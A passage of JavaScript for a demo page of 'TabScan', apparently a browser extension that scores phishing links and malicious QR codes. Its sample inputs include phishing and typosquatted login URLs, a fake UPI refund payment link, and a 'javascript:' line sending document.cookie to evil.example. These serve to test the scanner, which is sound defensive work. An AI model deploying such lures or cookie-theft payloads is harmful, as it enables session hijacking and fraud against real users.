(function () {
  "use strict";

  const Engine = globalThis.TabScanEngine || null;
  const QrLibs = globalThis.TabScanQrLibs || null;

  const STORAGE_KEY = "tabscan_web_demo_v2";
  const REDUCED_MOTION = window.matchMedia("(prefers-reduced-motion: reduce)").matches;

  const PRESETS = {
    "chatgpt-qr": {
      mode: "qr",
      payload: "https://devansh1723.github.io/my-phishing-site/",
      anchor: "",
    },
    "paypal-spoof": {
      mode: "link",
      payload: "https://paypa1-account-verify.top/login?session=expire",
      anchor: "PayPal Billing Security",
    },
    "upi-scam": {
      mode: "qr",
      payload: "upi://pay?pa=refund-support@ybl&pn=Instant%20Cashback&am=4999&cu=INR&tn=Claim%20Prize",
      anchor: "",
    },
    "wifi-open": {
      mode: "qr",
      payload: "WIFI:T:nopass;S:Airport_Free_WiFi;;",
      anchor: "",
    },
    shortener: {
      mode: "link",
      payload: "https://bit.ly/3xVerifyAccountNow",
      anchor: "Urgent Account Verification",
    },
    "script-xss": {
      mode: "qr",
      payload: "javascript:fetch('https://evil.example/steal?c='+document.cookie)",
      anchor: "",
    },
    "safe-google": {
      mode: "link",
      payload: "https://www.google.com/",
      anchor: "Google Search",
    },
  };

  const state = {
    onlineModel: Engine ? Engine.createEmptyOnlineModel() : { totalObserved: 0, feedbackUpdates: 0 },
    patterns: [],
    allowlistDomains: [],
    history: [],
    sandboxMode: "qr",
    currentAnalysis: null,
    activeFeatureIdx: 0,
    activeTechIdx: 0,
    vaultFilter: "all",
    vaultSearch: "",
    camStream: null,
    camTimer: null,
    camDetector: null,
    camLastRaw: "",
    camLastScanAt: 0,
    camRecent: [],
    currentCamAnalysis: null,
  };

  function $(id) {
    return document.getElementById(id);
  }

  function escapeHtml(value) {
    return String(value ?? "")
      .replace(/&/g, "&amp;")
      .replace(/</g, "&lt;")
      .replace(/>/g, "&gt;")
      .replace(/"/g, "&quot;")
      .replace(/'/g, "&#39;");
  }

  function verdictLabel(verdict) {
    if (verdict === "dangerous") return "UNSAFE";
    if (verdict === "caution") return "SUSPICIOUS";
    return "SAFE";
  }

  function isHttpOpenable(url) {
    if (!url) return false;
    try {
      const parsed = new URL(url);
      return parsed.protocol === "http:" || parsed.protocol === "https:";
    } catch {
      return false;
    }
  }

  function getOpenableTarget(analysis) {
    if (!analysis) return "";
    const candidate = analysis.resolvedUrl || analysis.payload?.url || analysis.displayTarget || analysis.rawContent;
    return isHttpOpenable(candidate) ? candidate : "";
  }

  function openTargetSafely(analysis) {
    const target = getOpenableTarget(analysis);
    if (!target) return;
    if (
      analysis.verdict === "dangerous" &&
      !window.confirm(`TabScan flagged this target as UNSAFE (${analysis.score}/100):\n\n${target}\n\nOpen in a new tab anyway?`)
    ) {
      return;
    }
    window.open(target, "_blank", "noopener,noreferrer");
  }

  function downloadBlob(blob, filename) {
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = filename;
    document.body.appendChild(a);
    a.click();
    a.remove();
    window.setTimeout(() => URL.revokeObjectURL(url), 1000);
  }

  /* ==========================================================================
     1. GLOBAL SCROLL PROGRESS, STICKY NAV, MOBILE DRAWER & MOTION EFFECTS
     ========================================================================== */
  function initGlobalChrome() {
    const progressEl = $("scroll-progress");
    const stickyNav = $("sticky-nav");
    const navDepthPill = $("nav-depth-pill");
    const parallaxEls = Array.from(document.querySelectorAll("[data-parallax-y]"));

    const sections = [
      { id: "top", label: "Hero" },
      { id: "overview", label: "Overview" },
      { id: "features", label: "Features" },
      { id: "tech-stack", label: "Tech Stack" },
      { id: "testbench", label: "Testbench" },
      { id: "downloads-preview", label: "Downloads" },
    ]
      .map((item) => ({ ...item, el: $(item.id) }))
      .filter((item) => item.el);

    const onScroll = () => {
      const y = window.scrollY || window.pageYOffset || 0;
      const vh = Math.max(1, window.innerHeight || 800);
      const maxScroll = Math.max(1, document.documentElement.scrollHeight - vh);
      const pct = Math.min(100, Math.max(0, (y / maxScroll) * 100));

      if (progressEl) {
        progressEl.style.width = `${pct.toFixed(1)}%`;
      }
      if (stickyNav) {
        stickyNav.classList.toggle("is-visible", y > 260);
      }
      if (navDepthPill && sections.length > 0) {
        let label = sections[0].label;
        for (const s of sections) {
          if (s.el.getBoundingClientRect().top <= vh * 0.38) {
            label = s.label;
          }
        }
        navDepthPill.textContent = `${Math.round(pct)}% \u2022 ${label}`;
      }

      if (!REDUCED_MOTION) {
        for (const el of parallaxEls) {
          const factor = Number.parseFloat(el.dataset.parallaxY || "0");
          const offset = Math.min(vh, y) * factor * -0.35;
          el.style.translate = `0px ${offset.toFixed(1)}px`;
        }
      }
    };

    window.addEventListener("scroll", onScroll, { passive: true });
    window.addEventListener("resize", onScroll, { passive: true });
    onScroll();

    // Reveal observer + animated counters
    const revealEls = Array.from(document.querySelectorAll(".reveal"));
    if ("IntersectionObserver" in window) {
      const revObs = new IntersectionObserver(
        (entries) => {
          for (const entry of entries) {
            if (entry.isIntersecting) {
              entry.target.classList.add("is-in");
              revObs.unobserve(entry.target);
            }
          }
        },
        { threshold: 0.12 },
      );
      revealEls.forEach((el) => revObs.observe(el));
    } else {
      revealEls.forEach((el) => el.classList.add("is-in"));
    }

    const countEls = Array.from(document.querySelectorAll("[data-count-to]"));
    const animateCount = (el) => {
      if (el.dataset.counted === "1") return;
      el.dataset.counted = "1";
      const target = Number.parseFloat(el.dataset.countTo || "0");
      const suffix = el.dataset.countSuffix || "";
      if (REDUCED_MOTION || !Number.isFinite(target)) {
        el.textContent = `${target}${suffix}`;
        return;
      }
      const start = performance.now();
      const duration = 900;
      const tick = (now) => {
        const t = Math.min(1, (now - start) / duration);
        const eased = 1 - Math.pow(1 - t, 3);
        el.textContent = `${Math.round(target * eased)}${suffix}`;
        if (t < 1) {
          window.requestAnimationFrame(tick);
        } else {
          el.textContent = `${target}${suffix}`;
        }
      };
      window.requestAnimationFrame(tick);
    };

    if ("IntersectionObserver" in window && countEls.length > 0) {
      const cntObs = new IntersectionObserver(
        (entries) => {
          for (const entry of entries) {
            if (entry.isIntersecting) {
              animateCount(entry.target);
              cntObs.unobserve(entry.target);
            }
          }
        },
        { threshold: 0.3 },
      );
      countEls.forEach((el) => cntObs.observe(el));
    }

    // Mobile drawer
    const drawer = $("mobile-drawer");
    $("mobile-menu-open")?.addEventListener("click", () => {
      if (drawer) drawer.hidden = false;
    });
    $("mobile-menu-close")?.addEventListener("click", () => {
      if (drawer) drawer.hidden = true;
    });
    drawer?.addEventListener("click", (e) => {
      if (e.target === drawer) drawer.hidden = true;
    });
    drawer?.querySelectorAll("a").forEach((link) => {
      link.addEventListener("click", () => {
        drawer.hidden = true;
      });
    });

    // Cursor spotlight + magnetic buttons
    if (!REDUCED_MOTION) {
      document.querySelectorAll(".bento-card, .wheel-card").forEach((card) => {
        card.addEventListener("pointermove", (e) => {
          const rect = card.getBoundingClientRect();
          card.style.setProperty("--mx", `${(e.clientX - rect.left).toFixed(1)}px`);
          card.style.setProperty("--my", `${(e.clientY - rect.top).toFixed(1)}px`);
        });
      });

      document.querySelectorAll("[data-magnetic]").forEach((btn) => {
        btn.addEventListener("pointermove", (e) => {
          const rect = btn.getBoundingClientRect();
          const dx = (e.clientX - (rect.left + rect.width * 0.5)) * 0.2;
          const dy = (e.clientY - (rect.top + rect.height * 0.5)) * 0.24;
          btn.style.transform = `translate3d(${dx.toFixed(1)}px, ${dy.toFixed(1)}px, 0)`;
        });
        btn.addEventListener("pointerleave", () => {
          btn.style.transform = "";
        });
      });
    }
  }

  /* ==========================================================================
     2. HERO 3D DYNAMIC & INTERACTIVE AUTO-SCROLLING CIRCULAR WHEEL
     ========================================================================== */
  function initHeroCircularWheel() {
    const stage = $("hero-wheel-stage");
    const ring = $("hero-wheel-ring");
    if (!stage || !ring) return;

    const cards = Array.from(ring.querySelectorAll(".wheel-card"));
    const count = cards.length;
    if (count === 0) return;

    const indexPill = $("wheel-index-pill");
    const activeLabelEl = $("wheel-active-label");
    const dotsWrap = $("wheel-dots");
    const pauseBtn = $("wheel-pause-btn");
    const prevBtn = $("wheel-prev-btn");
    const nextBtn = $("wheel-next-btn");

    // Draw real QR inside the camera card
    const wheelQr = $("wheel-qr-sample");
    if (wheelQr && QrLibs?.qrToCanvas) {
      QrLibs.qrToCanvas(wheelQr, "https://devansh1723.github.io/my-phishing-site/", 46);
    }

    const stepRad = (Math.PI * 2) / count;
    let angle = 0;
    let targetAngle = 0;
    let velocity = 0;
    let autoSpin = !REDUCED_MOTION;
    let isHovered = false;
    let isDragging = false;
    let dragStartX = 0;
    let dragStartAngle = 0;
    let dragMoved = 0;
    let lastDragX = 0;
    let lastDragTime = 0;
    let frontIndex = 0;

    // Build pagination dots
    const dots = [];
    if (dotsWrap) {
      dotsWrap.innerHTML = "";
      cards.forEach((_, idx) => {
        const dot = document.createElement("button");
        dot.type = "button";
        dot.className = "wheel-dot";
        dot.setAttribute("aria-label", `Focus wheel card ${idx + 1}`);
        dot.addEventListener("click", () => focusCard(idx));
        dotsWrap.appendChild(dot);
        dots.push(dot);
      });
    }

    function normalizeAngle(rad) {
      let a = rad % (Math.PI * 2);
      if (a > Math.PI) a -= Math.PI * 2;
      if (a < -Math.PI) a += Math.PI * 2;
      return a;
    }

    function focusCard(idx) {
      const desiredMod = -idx * stepRad;
      const diff = normalizeAngle(desiredMod - targetAngle);
      targetAngle += diff;
      velocity = 0;
    }

    function updateDock(idx) {
      if (indexPill) indexPill.textContent = `${idx + 1} / ${count}`;
      if (activeLabelEl) activeLabelEl.textContent = cards[idx]?.dataset.label || "";
      dots.forEach((dot, i) => dot.classList.toggle("is-active", i === idx));
      cards.forEach((card, i) => card.classList.toggle("is-front", i === idx));
    }

    function activateCardAction(card) {
      const presetKey = card.dataset.preset;
      const targetSel = card.dataset.target;
      const tabKey = card.dataset.tab;
      const href = card.dataset.href;

      if (href) {
        window.location.href = href;
        return;
      }

      if (presetKey && PRESETS[presetKey]) {
        const preset = PRESETS[presetKey];
        const payloadInput = $("tb-payload-input");
        const anchorInput = $("tb-anchor-input");
        if (payloadInput && anchorInput) {
          switchTestbenchTab("analyzer");
          setSandboxMode(preset.mode);
          payloadInput.value = preset.payload;
          anchorInput.value = preset.anchor || "";
          runTestbenchAnalysis();
        }
        $("testbench")?.scrollIntoView({ behavior: "smooth" });
        return;
      }

      if (tabKey) {
        switchTestbenchTab(tabKey);
      }
      if (targetSel) {
        document.querySelector(targetSel)?.scrollIntoView({ behavior: "smooth" });
      }
    }

    // Drag & Throw Momentum
    stage.addEventListener("pointerdown", (e) => {
      if (e.button !== 0) return;
      isDragging = true;
      dragMoved = 0;
      dragStartX = e.clientX;
      lastDragX = e.clientX;
      lastDragTime = performance.now();
      dragStartAngle = targetAngle;
      velocity = 0;
      stage.classList.add("is-dragging");
      stage.setPointerCapture?.(e.pointerId);
    });

    stage.addEventListener("pointermove", (e) => {
      if (!isDragging) return;
      const dx = e.clientX - dragStartX;
      dragMoved = Math.max(dragMoved, Math.abs(dx));
      const now = performance.now();
      const dt = Math.max(8, now - lastDragTime);
      const instDx = e.clientX - lastDragX;
      velocity = (instDx / dt) * 0.045;
      lastDragX = e.clientX;
      lastDragTime = now;

      targetAngle = dragStartAngle + dx * 0.0046;
      angle = targetAngle;
    });

    const endDrag = (e) => {
      if (!isDragging) return;
      isDragging = false;
      stage.classList.remove("is-dragging");
      try {
        stage.releasePointerCapture?.(e.pointerId);
      } catch {
        // Ignore if pointer was not captured.
      }
    };

    stage.addEventListener("pointerup", endDrag);
    stage.addEventListener("pointercancel", endDrag);

    stage.addEventListener("mouseenter", () => {
      isHovered = true;
    });
    stage.addEventListener("mouseleave", () => {
      isHovered = false;
    });

    // Horizontal trackpad / shift-wheel scrub on stage
    stage.addEventListener(
      "wheel",
      (e) => {
        const delta = Math.abs(e.deltaX) > Math.abs(e.deltaY) ? e.deltaX : e.shiftKey ? e.deltaY : 0;
        if (Math.abs(delta) > 1) {
          e.preventDefault();
          targetAngle -= delta * 0.0022;
        }
      },
      { passive: false },
    );

    // Keyboard navigation
    stage.addEventListener("keydown", (e) => {
      if (e.key === "ArrowLeft") {
        e.preventDefault();
        focusCard((frontIndex - 1 + count) % count);
      } else if (e.key === "ArrowRight") {
        e.preventDefault();
        focusCard((frontIndex + 1) % count);
      }
    });

    cards.forEach((card, idx) => {
      card.addEventListener("click", () => {
        if (dragMoved > 8) return;
        if (idx === frontIndex) {
          activateCardAction(card);
        } else {
          focusCard(idx);
        }
      });
    });

    prevBtn?.addEventListener("click", () => {
      focusCard((frontIndex - 1 + count) % count);
    });

    nextBtn?.addEventListener("click", () => {
      focusCard((frontIndex + 1) % count);
    });

    const syncPauseLabel = () => {
      if (pauseBtn) {
        pauseBtn.textContent = autoSpin ? "Auto-Spin: ON" : "Auto-Spin: OFF";
      }
    };
    syncPauseLabel();

    pauseBtn?.addEventListener("click", () => {
      autoSpin = !autoSpin;
      syncPauseLabel();
    });

    // Continuous Animation Loop (3D Circular Orbit)
    let lastTime = performance.now();
    function tick(now) {
      const dt = Math.min(0.05, (now - lastTime) / 1000);
      lastTime = now;

      if (!isDragging) {
        if (Math.abs(velocity) > 0.0004) {
          targetAngle += velocity;
          velocity *= 0.92;
        } else if (autoSpin && !isHovered) {
          targetAngle -= dt * 0.24;
        }
        angle += (targetAngle - angle) * 0.14;
      }

      const stageWidth = stage.clientWidth || 1000;
      const scrollSpread = Math.min(1.15, (window.scrollY || 0) / 700);
      const radiusX = Math.min(560, Math.max(245, stageWidth * (0.445 + scrollSpread * 0.04)));
      const radiusZ = Math.min(250, Math.max(145, stageWidth * 0.2));
      const arcDip = stageWidth < 680 ? 20 : 30;

      let bestIdx = 0;
      let bestCos = -2;

      for (let i = 0; i < count; i++) {
        const theta = normalizeAngle(angle + i * stepRad);
        const sinA = Math.sin(theta);
        const cosA = Math.cos(theta);

        if (cosA > bestCos) {
          bestCos = cosA;
          bestIdx = i;
        }

        const x = sinA * radiusX;
        const z = (cosA - 1) * radiusZ;
        const y = (1 - cosA) * arcDip;
        const rotY = (-theta * 180) / Math.PI * 0.42;
        const rotZ = sinA * -4.2;
        const scale = 0.72 + 0.34 * ((cosA + 1) * 0.5);
        const opacity = cosA > -0.24 ? Math.min(1, Math.max(0, (cosA + 0.24) * 1.48)) : 0;
        const zIndex = Math.round((cosA + 1) * 100);

        const card = cards[i];
        card.style.transform = `translate3d(${x.toFixed(1)}px, ${y.toFixed(1)}px, ${z.toFixed(1)}px) rotateY(${rotY.toFixed(2)}deg) rotateZ(${rotZ.toFixed(2)}deg) scale(${scale.toFixed(3)})`;
        card.style.opacity = opacity.toFixed(3);
        card.style.zIndex = String(zIndex);
        card.style.pointerEvents = opacity > 0.26 ? "auto" : "none";
      }

      if (bestIdx !== frontIndex) {
        frontIndex = bestIdx;
        updateDock(frontIndex);
      }

      window.requestAnimationFrame(tick);
    }

    updateDock(0);
    window.requestAnimationFrame(tick);
  }

  /* ==========================================================================
     3. TINYPOD-STYLE STICKY SCROLL-DRIVEN FEATURES SHOWCASE
     ========================================================================== */
  const FEATURE_SCENES = [
    {
      url: "https://conference-standee.example/checkin",
      tag: "01 \u2022 DOM OBSERVER",
      verdictClass: "caution",
      verdictText: "WATCHING DOM",
      footer: "1 / 5 \u2022 Intersection + Mutation Observers",
      progress: "20%",
      html: `
        <div style="display:flex;align-items:center;gap:14px;padding:14px;border-radius:16px;background:rgba(255,255,255,0.06);border:1px solid rgba(255,255,255,0.1);">
          <div style="width:58px;height:58px;border-radius:12px;background:#fff;padding:6px;display:grid;place-items:center;flex-shrink:0;">
            <div style="width:100%;height:100%;border:3px solid #0b1117;border-radius:4px;position:relative;">
              <span style="position:absolute;inset:8px;background:#0b1117;"></span>
            </div>
          </div>
          <div>
            <div style="font-weight:700;font-size:0.98rem;">3 QR Elements Detected on Page</div>
            <div style="font-size:0.8rem;color:#94a3b8;margin-top:4px;">&lt;img&gt;, &lt;canvas&gt; &amp; &lt;svg&gt; decoded silently with BarcodeDetector + jsQR.</div>
          </div>
        </div>
        <div style="margin-top:14px;display:grid;grid-template-columns:1fr 1fr;gap:10px;font-family:var(--font-mono);font-size:0.74rem;">
          <div style="padding:10px;border-radius:12px;background:rgba(16,185,129,0.12);color:#6ee7b7;">IMG QR &rarr; Decoded</div>
          <div style="padding:10px;border-radius:12px;background:rgba(12,136,240,0.18);color:#7dd3fc;">Canvas QR &rarr; Decoded</div>
        </div>
      `,
    },
    {
      url: "https://bit.ly/3xVerifyAccountNow \u2192 paypa1-verify.top",
      tag: "02 \u2022 ML v3.0 PIPELINE",
      verdictClass: "dangerous",
      verdictText: "SCORE 11 / 100",
      footer: "2 / 5 \u2022 Unshortener + 25+ ML Features",
      progress: "40%",
      html: `
        <div style="padding:14px;border-radius:16px;background:rgba(225,29,72,0.14);border:1px solid rgba(244,63,94,0.34);">
          <div style="display:flex;justify-content:space-between;font-family:var(--font-mono);font-size:0.74rem;color:#fda4af;">
            <span>UNSHORTENED CHAIN</span>
            <span>94% PHISH PROB</span>
          </div>
          <div style="margin-top:8px;font-weight:700;font-size:1rem;">Brand Spoof + High-Abuse TLD</div>
          <ul style="margin:10px 0 0 18px;font-size:0.8rem;color:#fecdd3;display:grid;gap:4px;">
            <li>Lookalike brand token: <code>paypa1</code></li>
            <li>High-risk TLD <code>.top</code> + urgency path</li>
            <li>URLhaus &amp; lexical entropy checks ran locally</li>
          </ul>
        </div>
      `,
    },
    {
      url: "https://devansh1723.github.io/my-phishing-site/",
      tag: "03 \u2022 SHADOW DOM HUD",
      verdictClass: "dangerous",
      verdictText: "UNSAFE ALERT",
      footer: "3 / 5 \u2022 Compact X-Dismissible Card",
      progress: "60%",
      html: `
        <div class="hud-sim-card">
          <div class="hud-sim-head">
            <span class="verdict-pill dangerous">UNSAFE &bull; 14/100</span>
            <button type="button" class="hud-sim-close" title="Close HUD preview" aria-label="Close HUD preview">&times;</button>
          </div>
          <div style="font-weight:700;font-size:0.98rem;margin-top:10px;">Multi-tenant phishing lure detected</div>
          <div class="mono" style="font-size:0.74rem;color:#be123c;margin-top:4px;">https://devansh1723.github.io/my-phishing-site/</div>
          <p style="font-size:0.8rem;color:#475569;margin-top:8px;">
            Safe pages stay silent. Risk alerts let you dismiss with X/Esc, confirm scam, or open deliberately.
          </p>
          <div style="display:flex;gap:8px;margin-top:10px;">
            <span class="tb-btn primary" style="padding:5px 12px;font-size:0.72rem;">Open</span>
            <span class="tb-btn danger" style="padding:5px 12px;font-size:0.72rem;">Confirm Scam</span>
          </div>
        </div>
      `,
    },
    {
      url: "https://new-burner-domain-849.github.io/my-phishing-site/",
      tag: "04 \u2022 LOOPING FEEDBACK ML",
      verdictClass: "dangerous",
      verdictText: "92% PATTERN MATCH",
      footer: "4 / 5 \u2022 600 Structural Fingerprints",
      progress: "80%",
      html: `
        <div style="padding:16px;border-radius:16px;background:rgba(216,255,84,0.1);border:1px solid rgba(216,255,84,0.34);">
          <div class="mono" style="font-size:0.72rem;color:#d8ff54;">REPEAT SCAM FINGERPRINT HIT</div>
          <div style="font-weight:700;font-size:1.05rem;margin-top:6px;">Caught on a brand-new domain</div>
          <p style="font-size:0.82rem;color:#cbd5e1;margin-top:6px;">
            Even after attackers rotate URLs, TabScan matches host/path templates, query keys, and character trigrams stored locally in <code>tabscan_patterns_v1</code>.
          </p>
        </div>
      `,
    },
    {
      url: "chrome-extension://tabscan/scanner.html",
      tag: "05 \u2022 CAMERA & 500 MB VAULT",
      verdictClass: "safe",
      verdictText: "LOCAL VAULT READY",
      footer: "5 / 5 \u2022 Live Camera + ZIP Export",
      progress: "100%",
      html: `
        <div style="display:grid;grid-template-columns:1fr 1fr;gap:12px;">
          <div style="padding:14px;border-radius:14px;background:rgba(255,255,255,0.06);border:1px solid rgba(255,255,255,0.12);">
            <div class="mono" style="font-size:0.7rem;color:#7dd3fc;">CAMERA QR</div>
            <div style="font-weight:700;margin-top:6px;">Poster &amp; Photo Scan</div>
            <div style="font-size:0.78rem;color:#94a3b8;margin-top:4px;">Webcam + screenshot upload with 1-click Open.</div>
          </div>
          <div style="padding:14px;border-radius:14px;background:rgba(216,255,84,0.12);border:1px solid rgba(216,255,84,0.32);">
            <div class="mono" style="font-size:0.7rem;color:#d8ff54;">500 MB VAULT</div>
            <div style="font-weight:700;margin-top:6px;">Export .ZIP / .JSON</div>
            <div style="font-size:0.78rem;color:#cbd5e1;margin-top:4px;">CSV + JSON + ML model weights locally archived.</div>
          </div>
        </div>
      `,
    },
  ];

  function initStickyFeatures() {
    const chapters = Array.from(document.querySelectorAll(".feature-chapter[data-feature-step]"));
    const stageBody = $("stage-body");
    if (chapters.length === 0 || !stageBody) return;

    function setFeatureScene(idx) {
      const scene = FEATURE_SCENES[idx] || FEATURE_SCENES[0];
      state.activeFeatureIdx = idx;

      chapters.forEach((ch, i) => ch.classList.toggle("is-active", i === idx));

      $("stage-url-bar").textContent = scene.url;
      $("stage-step-tag").textContent = scene.tag;
      const chip = $("stage-verdict-chip");
      chip.className = `verdict-pill ${scene.verdictClass}`;
      chip.textContent = scene.verdictText;
      $("stage-footer-label").textContent = scene.footer;
      $("stage-progress-fill").style.width = scene.progress;

      stageBody.innerHTML = scene.html;
    }

    chapters.forEach((ch, idx) => {
      ch.addEventListener("click", () => setFeatureScene(idx));
    });

    const onScroll = () => {
      const probeY = (window.innerHeight || 800) * 0.44;
      let active = 0;
      chapters.forEach((ch, idx) => {
        if (ch.getBoundingClientRect().top <= probeY) {
          active = idx;
        }
      });
      if (active !== state.activeFeatureIdx) {
        setFeatureScene(active);
      }
    };

    window.addEventListener("scroll", onScroll, { passive: true });
    setFeatureScene(0);
  }

  /* ==========================================================================
     4. TINYPOD-INSPIRED TECH STACK TACTILE WHEEL DIAL
     ========================================================================== */
  const TECH_LAYERS = [
    {
      tag: "Layer 01",
      shortTitle: "Manifest V3 Core",
      badge: "LAYER 01 \u2022 EXTENSION RUNTIME",
      file: "manifest.json \u00b7 background.js",
      title: "Chromium Manifest V3 Service Worker",
      desc: "Event-driven ES module service worker orchestrating link unshortening, TabScan-ML-v3.0 scoring, URLhaus queries, looping feedback weights, and local vault backups.",
      specs: [
        ["Architecture", "Manifest V3 ES Module"],
        ["Permissions", "storage, unlimitedStorage, downloads, activeTab, tabs"],
        ["Content Watcher", "Intersection + Mutation Observers"],
        ["UI Isolation", "Shadow DOM Floating Alert HUD"],
      ],
    },
    {
      tag: "Layer 02",
      shortTitle: "Dual QR Decoder",
      badge: "LAYER 02 \u2022 QR EXTRACTION",
      file: "content.js \u00b7 scanner.js \u00b7 qr-libs.js",
      title: "BarcodeDetector + jsQR Fallback Engine",
      desc: "Decodes QR matrices from <img>, <canvas>, <svg>, live webcam streams, and uploaded screenshots using hardware BarcodeDetector plus pure-JS jsQR with 16px quiet-zone padding.",
      specs: [
        ["Primary Decoder", "Native BarcodeDetector API"],
        ["Universal Fallback", "jsQR with Dark-Mode Inversion"],
        ["Padding", "16px Quiet-Zone Auto Border"],
        ["Payloads Parsed", "URL, Wi-Fi, UPI/Crypto, SMS, vCard, Script"],
      ],
    },
    {
      tag: "Layer 03",
      shortTitle: "TabScan-ML-v3.0",
      badge: "LAYER 03 \u2022 CLASSIFIER",
      file: "background.js \u00b7 docs/engine.js",
      title: "25+ Feature On-Device Phishing Classifier",
      desc: "Evaluates lexical entropy, brand impersonation, concatenated lures, Punycode/IDN homographs, @ authority masking, multi-tenant hosts, and executable file schemes in milliseconds.",
      specs: [
        ["Scoring Tiers", "Safe (76\u2013100) \u00b7 Suspicious (45\u201375) \u00b7 Unsafe (0\u201344)"],
        ["Multi-Tenant Check", "github.io, vercel.app, forms.gle, netlify.app"],
        ["Domain Trust", "Registrable Domain + Safe Baselines"],
        ["Runtime", "100% Client-Side JavaScript"],
      ],
    },
    {
      tag: "Layer 04",
      shortTitle: "Looping Feedback",
      badge: "LAYER 04 \u2022 ADAPTIVE MEMORY",
      file: "tabscan_ml_model_v1 \u00b7 tabscan_patterns_v1",
      title: "Online SGD + 600-Pattern Scam Fingerprint Loop",
      desc: "Every surfed link updates bounded feature deltas and domain priors automatically, while Confirm Scam / Mark Safe actions reinforce structural templates and character trigrams.",
      specs: [
        ["Online Learner", "Logistic SGD (domainPriors + featureDeltas)"],
        ["Pattern Capacity", "Up to 600 Structural Fingerprints"],
        ["Similarity Match", "Host/Path Templates + Jaccard Trigrams"],
        ["Cross-Domain", "Catches Rotated Burner Phish URLs"],
      ],
    },
    {
      tag: "Layer 05",
      shortTitle: "Threat & AI Intel",
      badge: "LAYER 05 \u2022 OPTIONAL ENRICHMENT",
      file: "URLhaus API \u00b7 NVIDIA NIM API",
      title: "Redirect Expansion, URLhaus & Plain-English AI",
      desc: "Optionally expands shortened URLs, queries abuse.ch URLhaus live malware lists, and calls NVIDIA NIM (Nemotron 3.5 Bolt / Llama 3.3 / Mistral) for simple-words explanations.",
      specs: [
        ["Unshortener", "HEAD / GET + Meta / JS Redirect Chain"],
        ["Malware Feed", "urlhaus-api.abuse.ch (Toggleable)"],
        ["AI Summarizer", "NVIDIA NIM BYO Key + Local Fallback"],
        ["Privacy Guard", "Disabled or Offline-Safe Anytime"],
      ],
    },
    {
      tag: "Layer 06",
      shortTitle: "500 MB Local Vault",
      badge: "LAYER 06 \u2022 STORAGE & EXPORT",
      file: "IndexedDB \u00b7 Pure-JS CRC32 ZIP",
      title: "500 MB Local Vault & Self-Contained ZIP Exporter",
      desc: "Stores scan history, learned fingerprints, and model weights locally in IndexedDB with zero-dependency pure-JS CRC32 ZIP packaging (CSV + JSON + manifest).",
      specs: [
        ["Fallback Quota", "500 MB IndexedDB (unlimitedStorage)"],
        ["ZIP Archive", "Zero-Dependency CRC32 Pure JS"],
        ["Export Bundle", "CSV, JSON History, Patterns & ML Weights"],
        ["Migration", "Automatic Legacy ScamLens Key Import"],
      ],
    },
  ];

  function initTechDial() {
    const shell = $("tech-dial-shell");
    const nodesWrap = $("tech-dial-nodes");
    const ring = $("tech-dial-ring");
    if (!shell || !nodesWrap || !ring) return;

    const nodes = Array.from(nodesWrap.querySelectorAll(".dial-node"));
    const count = nodes.length;
    const radius = 122;

    nodes.forEach((node, idx) => {
      const deg = idx * (360 / count) - 90;
      const rad = (deg * Math.PI) / 180;
      const x = 155 + Math.cos(rad) * radius;
      const y = 155 + Math.sin(rad) * radius;
      node.style.left = `${x.toFixed(1)}px`;
      node.style.top = `${y.toFixed(1)}px`;
      node.addEventListener("click", () => selectTechLayer(idx));
    });

    function selectTechLayer(idx) {
      state.activeTechIdx = (idx + count) % count;
      const layer = TECH_LAYERS[state.activeTechIdx];

      nodes.forEach((n, i) => n.classList.toggle("is-active", i === state.activeTechIdx));
      const rot = state.activeTechIdx * (360 / count) - 30;
      ring.style.setProperty("--dial-rot", `${rot}deg`);

      $("dial-center-tag").textContent = layer.tag;
      $("dial-center-title").textContent = layer.shortTitle;
      $("tech-layer-badge").textContent = layer.badge;
      $("tech-layer-file").textContent = layer.file;
      $("tech-detail-title").textContent = layer.title;
      $("tech-detail-desc").textContent = layer.desc;

      $("tech-specs-grid").innerHTML = layer.specs
        .map(
          ([label, val]) =>
            `<div class="tech-spec-box"><span>${escapeHtml(label)}</span><strong>${escapeHtml(val)}</strong></div>`,
        )
        .join("");
    }

    $("dial-prev-btn")?.addEventListener("click", () => selectTechLayer(state.activeTechIdx - 1));
    $("dial-next-btn")?.addEventListener("click", () => selectTechLayer(state.activeTechIdx + 1));

    shell.addEventListener(
      "wheel",
      (e) => {
        if (Math.abs(e.deltaY) < 4 && Math.abs(e.deltaX) < 4) return;
        e.preventDefault();
        const dir = (e.deltaY || e.deltaX) > 0 ? 1 : -1;
        selectTechLayer(state.activeTechIdx + dir);
      },
      { passive: false },
    );

    selectTechLayer(0);
  }

  /* ==========================================================================
     5. INTEGRATED LIVE TESTBENCH (Real TabScanEngine + TabScanQrLibs)
     ========================================================================== */
  function saveDemoState() {
    try {
      localStorage.setItem(
        STORAGE_KEY,
        JSON.stringify({
          onlineModel: state.onlineModel,
          patterns: state.patterns.slice(0, 60),
          allowlistDomains: state.allowlistDomains.slice(0, 40),
          history: state.history.slice(0, 30),
        }),
      );
    } catch {
      // Ignore private browsing storage restrictions.
    }
  }

  function seedTestbenchState(forceReset = false) {
    if (!Engine) return;
    if (!forceReset) {
      try {
        const raw = localStorage.getItem(STORAGE_KEY);
        if (raw) {
          const parsed = JSON.parse(raw);
          if (parsed?.onlineModel && Array.isArray(parsed?.history) && parsed.history.length > 0) {
            state.onlineModel = parsed.onlineModel;
            state.patterns = Array.isArray(parsed.patterns) ? parsed.patterns : [];
            state.allowlistDomains = Array.isArray(parsed.allowlistDomains) ? parsed.allowlistDomains : [];
            state.history = parsed.history;
            return;
          }
        }
      } catch {
        // Fall through to clean seed.
      }
    }

    state.onlineModel = Engine.createEmptyOnlineModel();
    state.patterns = [];
    state.allowlistDomains = [];
    state.history = [];

    const seeds = [
      { source: "qr", rawContent: PRESETS["chatgpt-qr"].payload, anchorText: "" },
      { source: "link", rawContent: PRESETS["paypal-spoof"].payload, anchorText: PRESETS["paypal-spoof"].anchor },
      { source: "qr", rawContent: PRESETS["upi-scam"].payload, anchorText: "" },
      { source: "qr", rawContent: PRESETS["wifi-open"].payload, anchorText: "" },
      { source: "link", rawContent: PRESETS["safe-google"].payload, anchorText: "Google Search" },
    ];

    for (const item of seeds) {
      const base = Engine.analyzeScan(
        { ...item, allowlistDomains: state.allowlistDomains },
        state.onlineModel,
      );
      const looped = Engine.applyLoopingFeedback(
        base,
        state.patterns,
        state.allowlistDomains,
        state.onlineModel,
      );
      state.patterns = looped.updatedPatterns;
      state.onlineModel = looped.updatedModel;
      state.history.push({ ...looped.analysis, lastSeenAt: Date.now() });
    }
    saveDemoState();
  }

